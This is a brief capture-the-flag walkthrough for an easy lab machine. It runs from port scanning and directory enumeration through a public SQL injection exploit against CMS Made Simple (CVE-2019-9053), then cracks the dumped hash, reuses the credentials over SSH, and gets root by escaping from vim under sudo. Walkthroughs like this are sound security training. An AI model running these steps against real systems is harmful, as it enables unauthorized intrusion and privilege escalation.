# Simple CTF — Walkthrough

**Difficulty:** Easy | **Category:** CMS Exploitation / Linux Privesc

## Recon
```bash
nmap -sV -p- <TARGET_IP>
```
Typical ports: 21 (FTP), 22 (SSH), 80 (HTTP, CMS Made Simple).

## Enumeration
```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt
```
Confirms CMS Made Simple via `/CHANGELOG.txt` or footer version string.

## Exploitation — SQLi
```bash
searchsploit cms made simple
```
CVE-2019-9053 exploit script dumps the admin username/password hash via blind SQLi against the password-reset flow:
```bash
python2 exploit.py -u http://<TARGET_IP> -f
```
Returns `<hash>:<salt>`.

## Cracking
```bash
hashcat -m 20 -a 0 'hash:salt' /usr/share/wordlists/rockyou.txt
```
Try cracked credentials against SSH:
```bash
ssh mitch@<TARGET_IP>
```

## Privilege Escalation
```bash
sudo -l
```
Shows passwordless `sudo` for `vim`:
```bash
sudo vim -c ':!/bin/bash'
```
Root shell achieved.
